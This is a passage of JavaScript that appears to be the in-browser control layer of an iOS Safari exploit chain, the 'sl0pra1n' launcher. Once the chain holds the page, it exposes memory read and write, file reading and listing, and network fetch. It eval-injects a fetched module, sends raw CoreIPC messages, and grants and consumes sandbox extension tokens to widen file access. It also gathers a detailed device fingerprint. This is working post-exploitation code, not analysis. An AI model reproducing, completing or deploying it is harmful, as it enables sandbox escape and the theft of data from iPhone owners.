      if (!build) return info;
      var key = "", source = "", profileKey = "";
      try { if (build.key != null) key = String(build.key).trim(); } catch (e) {}
      try {
        if (build.profile && typeof build.profile === "object" && build.profile.source != null) {
          source = String(build.profile.source).trim();
        }
      } catch (e) {}
      try { if (build.profileKey != null) profileKey = String(build.profileKey).trim(); } catch (e) {}
      info.osVersion = key;
      var hay = source + " " + profileKey;
      var mb = /\b(\d+[A-Z]\d+[a-z]?)\b/.exec(source || hay);
      if (mb) info.osBuild = mb[1];
      var mm = /\b([A-Za-z]+\d+,\d+)\b/.exec(hay);
      if (mm) info.deviceModel = mm[1];
      return info;
    }
    function hbGetDeviceInfo() {
      var out = { ok: false, source: "held page", ts: Date.now() };
      try {
        var nav = window.navigator || {}, scr = window.screen || {};
        out.ok = true;
        out.userAgent = String(nav.userAgent || "");
        out.platform = String(nav.platform || "");
        out.vendor = String(nav.vendor || "");
        out.language = String(nav.language || "");
        out.languages = Array.isArray(nav.languages) ? nav.languages.slice(0, 10).map(String) : [];
        out.cookieEnabled = !!nav.cookieEnabled;
        out.onLine = (typeof nav.onLine === "boolean") ? nav.onLine : null;
        out.hardwareConcurrency = nav.hardwareConcurrency != null ? Number(nav.hardwareConcurrency) : null;
        out.deviceMemory = nav.deviceMemory != null ? Number(nav.deviceMemory) : null;
        out.maxTouchPoints = nav.maxTouchPoints != null ? Number(nav.maxTouchPoints) : null;
        out.pdfViewerEnabled = (typeof nav.pdfViewerEnabled === "boolean") ? nav.pdfViewerEnabled : null;
        out.doNotTrack = nav.doNotTrack != null ? String(nav.doNotTrack) : null;
        out.screen = { width: scr.width, height: scr.height, availWidth: scr.availWidth, availHeight: scr.availHeight,
                       colorDepth: scr.colorDepth, pixelDepth: scr.pixelDepth,
                       orientation: (scr.orientation && scr.orientation.type) || null };
        out.viewport = { innerWidth: window.innerWidth, innerHeight: window.innerHeight,
                         devicePixelRatio: window.devicePixelRatio,
                         outerWidth: window.outerWidth, outerHeight: window.outerHeight };
        try { out.timezone = Intl.DateTimeFormat().resolvedOptions().timeZone || ""; } catch (e) { out.timezone = ""; }
        out.timezoneOffsetMinutes = new Date().getTimezoneOffset();
        try { out.locale = Intl.DateTimeFormat().resolvedOptions().locale || ""; } catch (e) { out.locale = ""; }
        out.localTime = new Date().toString();
        try {
          if (window.performance && window.performance.memory) {
            var m = window.performance.memory;
            out.memory = { usedJSHeapSize: m.usedJSHeapSize, totalJSHeapSize: m.totalJSHeapSize, jsHeapSizeLimit: m.jsHeapSizeLimit };
          }
        } catch (e) {}
        try {
          var c = nav.connection || nav.mozConnection || nav.webkitConnection;
          if (c) out.connection = { effectiveType: c.effectiveType || null, type: c.type || null,
            downlink: c.downlink != null ? c.downlink : null, rtt: c.rtt != null ? c.rtt : null,
            saveData: typeof c.saveData === "boolean" ? c.saveData : null };
        } catch (e) {}
        try { out.href = String(location.href || ""); out.title = String(document.title || ""); } catch (e) {}
        try {
          var bi = hbParseBuildInfo();
          var ua = out.userAgent || "";
          var osVersion = bi.osVersion;
          if (!osVersion) {
            var mv = /Version\/([0-9]+(?:[._][0-9]+)*)/.exec(ua);
            if (!mv) mv = /(?:CPU (?:iPhone )?OS|OS)\s+([0-9]+(?:[._][0-9]+)*)/.exec(ua);
            if (mv) osVersion = mv[1].replace(/_/g, ".");
          }
          var osBuild = bi.osBuild;
          var deviceModel = bi.deviceModel;
          var chip = "";
          try {
            if (deviceModel && Object.prototype.hasOwnProperty.call(HB_CHIP_BY_MODEL, deviceModel)) {
              chip = HB_CHIP_BY_MODEL[deviceModel];
            }
          } catch (e) { chip = ""; }
          var osDisplay = "";
          if (osVersion && osBuild) osDisplay = osVersion + " (" + osBuild + ")";
          else if (osVersion) osDisplay = osVersion;
          else if (osBuild) osDisplay = osBuild;
          var deviceDisplay = chip || deviceModel || "";
          out.osVersion = osVersion;
          out.osBuild = osBuild;
          out.osDisplay = osDisplay;
          out.deviceModel = deviceModel;
          out.chip = chip;
          out.deviceDisplay = deviceDisplay;
        } catch (e) {
          out.osVersion = "";
          out.osBuild = "";
          out.osDisplay = "";
          out.deviceModel = "";
          out.chip = "";
          out.deviceDisplay = "";
        }
      } catch (e) { out.error = String(e && e.message || e); }
      return out;
    }
    function hbSnapshotPage() {
      var out = { ok: false, width: 0, height: 0, title: "", url: "", html: "", error: null };
      try {
        var doc = document;
        var w = Math.max(1, window.innerWidth || 980);
        var h = Math.max(1, window.innerHeight || 1741);
        out.width = w; out.height = h;
        out.title = String(doc.title || "");
        out.url = String(location.href || "");
        var clone = doc.documentElement.cloneNode(true);
        var scripts = clone.querySelectorAll("script");
        for (var s = 0; s < scripts.length; s++) { try { scripts[s].parentNode.removeChild(scripts[s]); } catch (e) {} }
        var overlays = clone.querySelectorAll("#nc8x-hb-overlay, #nc8x-fb-overlay");
        for (var o = 0; o < overlays.length; o++) { try { overlays[o].parentNode.removeChild(overlays[o]); } catch (e) {} }
        var ifr = clone.querySelectorAll("iframe");
        for (var f = 0; f < ifr.length; f++) {
          var ph = doc.createElement("div");
          ph.style.cssText = "padding:10px;border:1px dashed rgba(255,255,255,.35);border-radius:8px;font:11px monospace;color:#9fb0c4;";
          ph.textContent = "[iframe placeholder: " + (ifr[f].getAttribute("src") || "srcdoc") + "]";
          if (ifr[f].parentNode) ifr[f].parentNode.replaceChild(ph, ifr[f]);
        }
        var css = "";
        try {
          var sheets = doc.styleSheets || [];
          for (var i = 0; i < sheets.length; i++) {
            try {
              var rules = sheets[i].cssRules;
              if (rules) for (var j = 0; j < rules.length; j++) if (rules[j].cssText != null) css += rules[j].cssText + "\n";
            } catch (e) {}
          }
        } catch (e) {}
        if (!css) {
          try {
            var sts = doc.querySelectorAll("style");
            for (var k = 0; k < sts.length; k++) css += sts[k].textContent + "\n";
          } catch (e) {}
        }
        var head = clone.querySelector("head");
        if (!head) { head = doc.createElement("head"); clone.insertBefore(head, clone.firstChild); }
        var style = doc.createElement("style");
        style.textContent = css + "\nhtml,body{width:100%;height:100%;margin:0;}";
        head.appendChild(style);
        clone.setAttribute("xmlns", "http://www.w3.org/1999/xhtml");
        try { out.html = new XMLSerializer().serializeToString(clone); }
        catch (e) { out.html = clone.outerHTML; }
        out.ok = !!out.html;
      } catch (e) { out.error = String(e && e.message || e); }
      return out;
    }

    /* ---- CoreIPC / sandbox-extension host adapter (sys_extras.js) ----
       sys_extras.js is injected after the hold without a reload; these
       helpers surface its CoreIPC grant/read/consume path to the file
       browser iframe.  All are no-ops with an honest error until the module
       is injected and window.sys.coreipc exists. */
    function hbCoreIpc() {
      var s = hbSys();
      return (s && s.coreipc && (typeof s.coreipc === "object" || typeof s.coreipc === "function")) ? s.coreipc : null;
    }
    function hbCoreIpcStatus() {
      var s = hbSys(), c = hbCoreIpc();
      var methods = [];
      if (c) { try { methods = Object.keys(c); } catch (e) {} }
      return {
        ok: !!c, available: !!c, sysPresent: !!s,
        methods: methods,
        injector: "/tools/sys_extras_inject.js",
        module: "/native-call/sys_extras.js",
        note: c ? "window.sys.coreipc present" :
          "window.sys.coreipc absent: inject native-call/sys_extras.js (no reload) via tools/sys_extras_inject.js or WebInspector eval"
      };
    }
    /* Whitelisted CoreIPC app helpers. send/sendRaw are explicitly exposed
       as dangerous raw message sends; no memory writes are exposed here. */
    var HB_COREIPC_ALLOWED = { title: 1, urlbar: 1, clipboardString: 1, clipboardURL: 2, send: 2, sendRaw: 2 };
    function hbCoreIpcCall(method, args) {
      method = String(method == null ? "" : method);
      if (!Object.prototype.hasOwnProperty.call(HB_COREIPC_ALLOWED, method))
        return { ok: false, e: "unsupported-method", method: method,
                 note: "CoreIPC app allows only title, urlbar, clipboardString, clipboardURL, send, sendRaw" };
      var maxArgs = HB_COREIPC_ALLOWED[method];
      var a = args == null ? [] : (Array.isArray(args) ? args.slice() : [args]);
      if (a.length > maxArgs)
        return { ok: false, e: "args", method: method,
                 note: method + " accepts at most " + maxArgs + " argument(s)" };
      var isRaw = (method === "send" || method === "sendRaw");
      if (isRaw) {
        var m = a.length ? a[0] : null;
        if (!m || typeof m !== "object" || Array.isArray(m))
          return { ok: false, e: "args", method: method,
                   note: "raw message must be an object with name/dest and body or payload" };
        var msg = {};
        if (m.name != null) msg.name = m.name;
        if (m.dest != null) msg.dest = m.dest;
        if (m.body != null) msg.body = String(m.body);
        if (m.payload != null) msg.payload = String(m.payload);
        if (m.flags != null) msg.flags = Number(m.flags);
        if (msg.body == null && msg.payload == null)
          return { ok: false, e: "body", method: method,
                   note: "raw message needs body or payload" };
        var opts = {};
        if (a[1] && typeof a[1] === "object" && !Array.isArray(a[1])) {
          if (a[1].dry === true) opts.dry = true;
          if (a[1].connection === "net") opts.connection = "net";
          if (a[1].noRetry === true) opts.noRetry = true;
          if (a[1].retries != null) opts.retries = Number(a[1].retries);
        }
        var rc = hbCoreIpc();
        if (!rc || typeof rc[method] !== "function")
          return { ok: false, e: "unsupported", method: method,
                   note: hbCoreIpcStatus().note };
        try {
          var rr = rc[method](msg, opts);
          if (rr && typeof rr === "object") return rr;
          return { ok: false, e: "bad-result", method: method, result: rr };
        } catch (eR) {
          return { ok: false, e: "throw", method: method, m: String(eR && eR.message || eR) };
        }
      }
      for (var i = 0; i < a.length; i++) {
        if (typeof a[i] !== "string")
          return { ok: false, e: "args", method: method,
                   note: "argument " + (i + 1) + " must be a string" };
      }
      if (method === "urlbar") {
        var u = a.length ? a[0] : "";
        if (!u.length)
          return { ok: false, e: "url", method: method, note: "URL is required" };
        if (/^\s*file:/i.test(u))
          return { ok: false, e: "file-url-refused", method: method,
                   note: "0x0bb3 kills the sender on a file: URL; never send file: early" };
        if (u.indexOf("\0") >= 0)
          return { ok: false, e: "url", method: method, note: "URL contains NUL" };
      }
      if (method === "clipboardURL") {
        var cu = a.length ? a[0] : "";
        if (!cu.length || cu.indexOf("\0") >= 0)
          return { ok: false, e: "arg", method: method,
                   note: "clipboardURL requires a non-empty URL without NUL" };
        if (/^\s*file:/i.test(cu))
          return { ok: false, e: "file-url-refused", method: method,
                   note: "file: URLs are refused by the CoreIPC app UI" };
      }
      var c = hbCoreIpc();
      if (!c || typeof c[method] !== "function")
        return { ok: false, e: "unsupported", method: method,
                 note: hbCoreIpcStatus().note };
      try {
        var r = c[method].apply(c, a);
        if (r && typeof r === "object") return r;
        return { ok: false, e: "bad-result", method: method, result: r };
      } catch (e) {
        return { ok: false, e: "throw", method: method, m: String(e && e.message || e) };
      }
    }
    function hbInjectSysExtras() {
      return fetch("/native-call/sys_extras.js?v=" + Date.now(), { cache: "no-store" }).then(function (r) {
        if (!r.ok) throw new Error("HTTP " + r.status);
        return r.text();
      }).then(function (text) {
        (0, eval)(text);
        try {
          if (typeof window.__ncSysExtrasInstall === "function")
            window.__ncSysExtrasInstall(window.sys || window.NCSYS, window);
        } catch (e0) {}
        var st = hbCoreIpcStatus();
        st.injected = true;
        return st;
      }).catch(function (e) {
        return { ok: false, available: false, injected: false,
                 error: String(e && e.message || e) };
      });
    }
    function hbReadSandboxExtensionTokens(opts) {
      var c = hbCoreIpc();
      if (!c || typeof c.readGrantTokens !== "function")
        return { ok: false, e: "unsupported", note: hbCoreIpcStatus().note };
      try { return c.readGrantTokens(opts || {}); }
      catch (e) { return { ok: false, e: "throw", m: String(e && e.message || e) }; }
    }
    function hbConsumeSandboxExtension(token, opts) {
      var c = hbCoreIpc();
      if (!c || typeof c.consumeSandboxExtension !== "function")
        return { ok: false, e: "unsupported", note: hbCoreIpcStatus().note };
      try { return c.consumeSandboxExtension(token, opts || {}); }
      catch (e) { return { ok: false, e: "throw", m: String(e && e.message || e) }; }
    }
    function hbConsumeGrantedToken(index, opts) {
      var c = hbCoreIpc();
      if (!c || typeof c.consumeGrantedToken !== "function")
        return { ok: false, e: "unsupported", note: hbCoreIpcStatus().note };
      try { return c.consumeGrantedToken(index, opts || {}); }
      catch (e) { return { ok: false, e: "throw", m: String(e && e.message || e) }; }
    }
    function hbIssueSandboxExtension(cls, path, flags, opts) {
      var c = hbCoreIpc();
      if (!c || typeof c.issueSandboxExtension !== "function")
        return { ok: false, e: "unsupported", note: hbCoreIpcStatus().note };
      try { return c.issueSandboxExtension(cls, path, flags, opts || {}); }
      catch (e) { return { ok: false, e: "throw", m: String(e && e.message || e) }; }
    }
    function hbTokenKey(t) {
      if (!t) return "";
      var dec = t.dec || (t.raw && t.raw.dec) || "";
      return (t.source || "") + "|" +
        (t.bodyOffset != null ? t.bodyOffset : "") + "|" + dec + "|" +
        (t.impl || "") + "|" + (t.buf || "") + "|" + (t.len || "") + "|" +
        (t.handle || "") + "|" + (t.token || "");
    }
    function hbTokenKeys(rt) {
      var keys = {};
      if (!rt || !Array.isArray(rt.tokens)) return keys;
      for (var i = 0; i < rt.tokens.length; i++) {
        var t = rt.tokens[i];
        if (!t) continue;
        keys[hbTokenKey(t)] = true;
      }
      return keys;
    }
    function hbGrantSandboxExtension(paths, opts) {
      opts = opts || {};
      return new Promise(function (resolve) {
        var c = hbCoreIpc();
        if (!c || typeof c.grantPaths !== "function") {
          resolve({ ok: false, e: "unsupported", grant: null, tokens: null,
                    consumed: [], note: hbCoreIpcStatus().note });
          return;
        }
        var before = {};
        try {
          var pre = (typeof c.readGrantTokens === "function") ? c.readGrantTokens({}) : null;
          before = hbTokenKeys(pre);
        } catch (eB) {}
        var grantOpts = {};
        for (var k in opts) if (Object.prototype.hasOwnProperty.call(opts, k) &&
            k !== "waitMs" && k !== "pollMs" && k !== "consume" && k !== "parentDir")
          grantOpts[k] = opts[k];
        var grant;
        try { grant = c.grantPaths(paths, grantOpts); }
        catch (e0) { resolve({ ok: false, e: "throw", grant: null, error: String(e0 && e0.message || e0) }); return; }
        if (!grant || grant.ok !== true) {
          resolve({ ok: false, e: (grant && grant.e) || "grant", grant: grant,
                    tokens: null, consumed: [] });
          return;
        }
        if (opts.consume === false || opts.waitMs === 0) {
          resolve({ ok: true, grant: grant, tokens: null, consumed: [],
                    note: "grant sent; token polling skipped (consume:false/waitMs:0)" });
          return;
        }
        var waitMs = opts.waitMs == null ? 1500 : Number(opts.waitMs);
        if (!isFinite(waitMs) || waitMs < 0) waitMs = 1500;
        waitMs = Math.min(Math.floor(waitMs), 5000);
        var pollMs = opts.pollMs == null ? 100 : Number(opts.pollMs);
        if (!isFinite(pollMs) || pollMs < 20) pollMs = 20;
        pollMs = Math.min(Math.floor(pollMs), 500);
        var started = Date.now();
        var lastRt = null, lastErr = null;
        function finish(o) { resolve(o); }
        function tick() {
          var rt = null;
          try { rt = c.readGrantTokens({}); }
          catch (e1) { lastErr = String(e1 && e1.message || e1); }
          if (rt) lastRt = rt;
          if (rt && rt.ok && Array.isArray(rt.tokens)) {
            var fresh = [];
            for (var i = 0; i < rt.tokens.length; i++) {
              var t = rt.tokens[i];
              if (!t || !t.token) continue;
              var key = hbTokenKey(t);
              if (!before[key]) fresh.push(t);
            }
            if (fresh.length) {
              var consumed = [];
              if (opts.consume !== false && typeof c.consumeSandboxExtension === "function") {
                for (var j = 0; j < fresh.length; j++) {
                  var cr = null;
                  try { cr = c.consumeSandboxExtension(fresh[j].token, {}); }
                  catch (e2) { cr = { ok: false, e: "throw", m: String(e2 && e2.message || e2) }; }
                  consumed.push(cr);
                }
              }
              var allOk = opts.consume === false ? true :
                consumed.every(function (x) { return x && x.ok === true; });
              finish({ ok: allOk, grant: grant, tokens: rt, freshTokens: fresh,
                       consumed: consumed, waitedMs: Date.now() - started,
                       note: allOk ? "grant token observed and consumed" :
                         "grant token observed but consume failed; inspect consumed[]" });
              return;
            }
          }
          var elapsed = Date.now() - started;
          if (elapsed >= waitMs) {
            finish({ ok: false, e: "timeout", grant: grant, tokens: lastRt,
                     freshTokens: [], consumed: [], waitedMs: elapsed,
                     lastErr: lastErr,
                     note: "PerformDragOperation/token (vector or incoming 0xdfb) not observed within " + waitMs +
                           " ms; call readSandboxExtensionTokens later (async UI turn)" });
            return;
          }
          setTimeout(tick, Math.min(pollMs, Math.max(1, waitMs - elapsed)));
        }
        setTimeout(tick, Math.min(pollMs, waitMs));
      });
    }

    window.__halfMountedAt = Date.now();
    window.__halfHost = {
      openFileBrowser: hbOpenFileBrowser,
      getChainLog: hbGetChainLog,
      getStatus: hbGetStatus,
      getCapabilities: hbGetCapabilities,
      memRead: hbMemRead,
      memWrite: hbMemWrite,
      getTargetFlags: hbGetTargetFlags,
      copyText: hbCopyText,
      netFetch: hbNetFetch,
      readFile: hbReadFile,
      listFiles: hbListFiles,
      postUrl: hbPostUrl,
      getDeviceInfo: hbGetDeviceInfo,
      snapshotPage: hbSnapshotPage,
      coreipcStatus: hbCoreIpcStatus,
      coreipcCall: hbCoreIpcCall,
      injectSysExtras: hbInjectSysExtras,
      grantSandboxExtension: hbGrantSandboxExtension,
      readSandboxExtensionTokens: hbReadSandboxExtensionTokens,
      consumeSandboxExtension: hbConsumeSandboxExtension,
      consumeGrantedToken: hbConsumeGrantedToken,
      issueSandboxExtension: hbIssueSandboxExtension
    };

    var CONTENT_W = window.__halfContentW || 390;

    function hideHostButton() {
      try { if (window.__fbButton) window.__fbButton.style.display = "none"; } catch (e) {}
    }
    function restoreHostButton() {
      try {
        var fbOpen = !!(window.__fbRoot && window.__fbRoot.style && window.__fbRoot.style.display !== "none");
        if (window.__fbButton && !fbOpen) window.__fbButton.style.display = "";
      } catch (e) {}
    }
    function refitHalfboard() {
      var f = window.__halfFrame;
      if (!f) return;
      var lw = window.innerWidth || CONTENT_W;
      var lh = window.innerHeight || 0;
      var s = lw / CONTENT_W;
      var ch = Math.round((lh / s) * 100) / 100;
      f.style.width = CONTENT_W + "px";
      f.style.height = ch + "px";
      f.style.transform = "scale(" + s + ")";
      if (window.__halfScale) {
        window.__halfScale.contentW = CONTENT_W;
        window.__halfScale.contentH = ch;
        window.__halfScale.scale = s;
      }
    }

    function closeHalfboard() {
      halfUserClosed = true;
      var ov = document.getElementById("nc8x-hb-overlay");
      if (ov) ov.style.display = "none";
      restoreHostButton();
    }

    /* Post-hold viewport lock: the chain page intentionally runs without a
     * viewport meta (980 CSS px layout; RESEARCH.md §1.7.1 C6).  Once the hold
     * is landed and Halfboard is mounting, switch the host document to the
     * device viewport and lock document scrolling so iOS Safari cannot pan/
     * scroll the held page or its overlay.  Dynamic meta insertion re-lays out
     * the post-repair DOM only; chain/exploit timing is untouched. */
    function lockHeldViewport() {
      try {
        var d = document, de = d.documentElement, b = d.body;
        if (d.head && !d.querySelector('meta[name="viewport"]')) {
          var m = d.createElement('meta');
          m.setAttribute('name', 'viewport');
          m.setAttribute('content',
            'width=device-width,initial-scale=1,maximum-scale=1,' +
            'user-scalable=no,viewport-fit=cover');
          d.head.appendChild(m);
        }
        if (de && de.style) {
          de.style.overflow = 'hidden';
          de.style.overscrollBehavior = 'none';
          de.style.width = '100%';
          de.style.height = '100%';
          de.style.margin = '0';
          de.style.padding = '0';
        }
        if (b && b.style) {
          b.style.overflow = 'hidden';
          b.style.overscrollBehavior = 'none';
          b.style.width = '100%';
          b.style.height = '100%';
          b.style.margin = '0';
          b.style.padding = '0';
        }
        try { window.scrollTo(0, 0); } catch (e2) {}
      } catch (e) {}
    }

    function mountHalfboard() {
      if (window.__halfFrame) return true;
      if (!document.body) return false;
      lockHeldViewport();
      var LW = window.innerWidth || CONTENT_W;
      var LH = window.innerHeight || 0;
      var scale = LW / CONTENT_W;
      var contentH = Math.round((LH / scale) * 100) / 100;

      var ov = document.createElement("div");
      ov.id = "nc8x-hb-overlay";
      ov.setAttribute("aria-label", "sl0pra1n launcher");
      ov.style.cssText = "position:fixed;left:0;top:0;width:100vw;height:100vh;z-index:2147483647;background:#0a0f24;overflow:hidden;display:block;margin:0;padding:0;";
      var ld = document.createElement("div");
      ld.id = "nc8x-hb-loading";
      ld.textContent = "Loading sl0pra1n\u2026";
      ld.style.cssText = "position:absolute;left:0;top:0;right:0;bottom:0;display:flex;align-items:center;justify-content:center;color:#e8eef5;font:600 34px/1.4 -apple-system,BlinkMacSystemFont,Segoe UI,Roboto,sans-serif;background:#0a0f24;z-index:1;";
      ov.appendChild(ld);

      var f = document.createElement("iframe");
      f.id = "nc8x-hb-frame";
      f.title = "sl0pra1n";
      f.style.cssText = "position:absolute;left:0;top:0;margin:0;border:0;display:block;background:#0a0f24;z-index:2;" +
        "width:" + CONTENT_W + "px;height:" + contentH + "px;" +
        "transform-origin:0 0;transform:scale(" + scale + ");";

      function refit() {
        var lw = window.innerWidth || CONTENT_W;
        var lh = window.innerHeight || 0;
        var s = lw / CONTENT_W;
        f.style.width = CONTENT_W + "px";
        f.style.height = Math.round((lh / s) * 100) / 100 + "px";
        f.style.transform = "scale(" + s + ")";
        if (window.__halfScale) {
          window.__halfScale.contentW = CONTENT_W;
          window.__halfScale.contentH = Math.round((lh / s) * 100) / 100;
          window.__halfScale.scale = s;
        }
      }
      window.addEventListener("resize", refit);
      try {
        if (window.visualViewport && typeof window.visualViewport.addEventListener === "function") {
          window.visualViewport.addEventListener("resize", refit);
        }
      } catch (e) {}

      ov.appendChild(f);
      document.body.appendChild(ov);
      window.__halfFrame = f;
      window.__halfOverlay = ov;
      window.__halfScale = { contentW: CONTENT_W, contentH: contentH, scale: scale };
      hideHostButton();

      fetch("/tools/halfboard.html?v=" + Date.now(), { cache: "no-store" })
        .then(function (r) {
          if (!r || r.ok === false) throw new Error("HTTP " + (r ? r.status : "error"));
          return r.text();
        })
        .then(function (t) {
          f.srcdoc = t;
          if (ld && ld.parentNode) ld.parentNode.removeChild(ld);
          window.__halfReady = true;
          return "mounted halfboard w=" + CONTENT_W + " h=" + contentH + " scale=" + scale.toFixed(4);
        })
        .catch(function (e) {
          window.__halfErr = String(e && e.message || e);
          if (ld) {
            ld.textContent = "Could not load sl0pra1n: " + window.__halfErr;
            ld.style.fontSize = "24px";
            ld.style.padding = "24px";
            ld.style.textAlign = "center";
          }
        });
      return true;
    }

    function openHalfboard() {
      halfUserClosed = false;
      if (!window.__halfFrame) {
        if (!mountHalfboard()) return false;
      }
      var ov = document.getElementById("nc8x-hb-overlay");
      if (ov) {
        ov.style.display = "block";
        refitHalfboard();
        hideHostButton();
      }
      return true;
    }

    function halfCheckComplete() {
      if (halfUserClosed) return false;
      if (!hbIsComplete()) return false;
      if (halfWatchTimer) { try { clearInterval(halfWatchTimer); } catch (e) {} halfWatchTimer = null; }
      window.__halfAutoShown = true;
      window.__halfAutoShownAt = Date.now();
      window.__halfAutoShownSignal = hbCompleteSignal();
      openHalfboard();
      return true;
    }

    window.__ncCloseHalfboard = closeHalfboard;
    window.__ncOpenHalfboard = openHalfboard;
    window.__ncHalfboardCheck = halfCheckComplete;
    window.__halfAutoShown = false;

    if (window.__halfFrame) {
      openHalfboard();
      return "reuse halfboard frame";
    }

    if (halfCheckComplete()) {
      return "halfboard auto-opened (chain complete)";
    }

    halfWatchTimer = setInterval(halfCheckComplete, 300);
    window.__halfWatchTimer = halfWatchTimer;
    return "halfboard watcher armed (waiting for chain completion)";
  } catch (e) {
    return "ERR " + String(e && e.message || e);
  }
})();
